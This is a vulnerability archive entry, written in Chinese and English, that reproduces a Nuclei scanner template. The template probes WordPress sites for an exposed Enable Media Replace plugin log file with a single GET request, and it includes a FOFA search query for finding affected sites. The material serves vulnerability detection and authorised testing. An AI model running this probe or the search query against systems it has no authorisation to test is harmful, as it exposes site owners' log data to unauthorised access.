---
title: 'wp-enable-media-replace-log: WordPress Plugin Enable Media Replace - Log File Exposure'
cve: ''
severity: 中危
type: ''
vendor: wordpress
product: WordPress Plugin Enable Media Replace
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/logs/wp-enable-media-replace-log.yaml
biupoc_url: https://poc.biu.life/ti/0MYuEPPkW0y3VQ-RWwraE0r4laPIuyOOowmFjRVAmw1I_2ssUz2XKSiy30SlNXah751FwaRVQplk7Nvd_P-QZUJPpbM_XkKYLgfQBH_U8co46Oa7aTGepC8sx7xf0R27CdnnSg
references:
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-plugin-enable-media-replace-log-file-exposure_28505
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20481359978
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20481359619
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.7
---

# wp-enable-media-replace-log: WordPress Plugin Enable Media Replace - Log File Exposure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/0MYuEPPkW0y3VQ-RWwraE0r4laPIuyOOowmFjRVAmw1I_2ssUz2XKSiy30SlNXah751FwaRVQplk7Nvd_P-QZUJPpbM_XkKYLgfQBH_U8co46Oa7aTGepC8sx7xf0R27CdnnSg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：WordPress Plugin Enable Media Replace
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

The WordPress plugin "Enable Media Replace" (enable-media-replace) bundles a ShortPixel-based logger that writes a plugin-specific log file into the WordPress uploads directory, typically as `wp-content/uploads/EnableMediaReplace.log`.

## PoC

```yaml
id: wp-enable-media-replace-log

info:
  name: WordPress Plugin Enable Media Replace - Log File Exposure
  author: DhiyaneshDk
  severity: medium
  description: |
    The WordPress plugin "Enable Media Replace" (enable-media-replace) bundles a ShortPixel-based logger that writes a plugin-specific log file into the WordPress uploads directory, typically as `wp-content/uploads/EnableMediaReplace.log`.
  reference:
    - https://wordpress.org/plugins/enable-media-replace/
  metadata:
    verified: true
    max-request: 1
    fofa-query: body="/plugins/enable-media-replace/"
  tags: wordpress,wp,wp-plugin,enable-media-replace,log,exposure,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/uploads/EnableMediaReplace.log"

    matchers:
      - type: dsl
        dsl:
          - 'contains_all(body, "Deprecated", "enable-media-replace")'
          - 'status_code == 200'
        condition: and
# digest: 4a0a00473045022100d24ce178c3dca29e92236fd40ab9d146b8a29c6bc2a6b52b8f9f8714dede31bd022054af12d603d3e598b42964f8c25e3832a0db769ca90ef44fc470fbe6cd8cd1e6:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-enable-media-replace-log-wordpress-plugin-enable-media-replace-log-file-exposure.yaml`](../../pocs/2026/2026_wp-enable-media-replace-log-wordpress-plugin-enable-media-replace-log-file-exposure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/logs/wp-enable-media-replace-log.yaml
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-plugin-enable-media-replace-log-file-exposure_28505
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20481359978
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20481359619
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.7
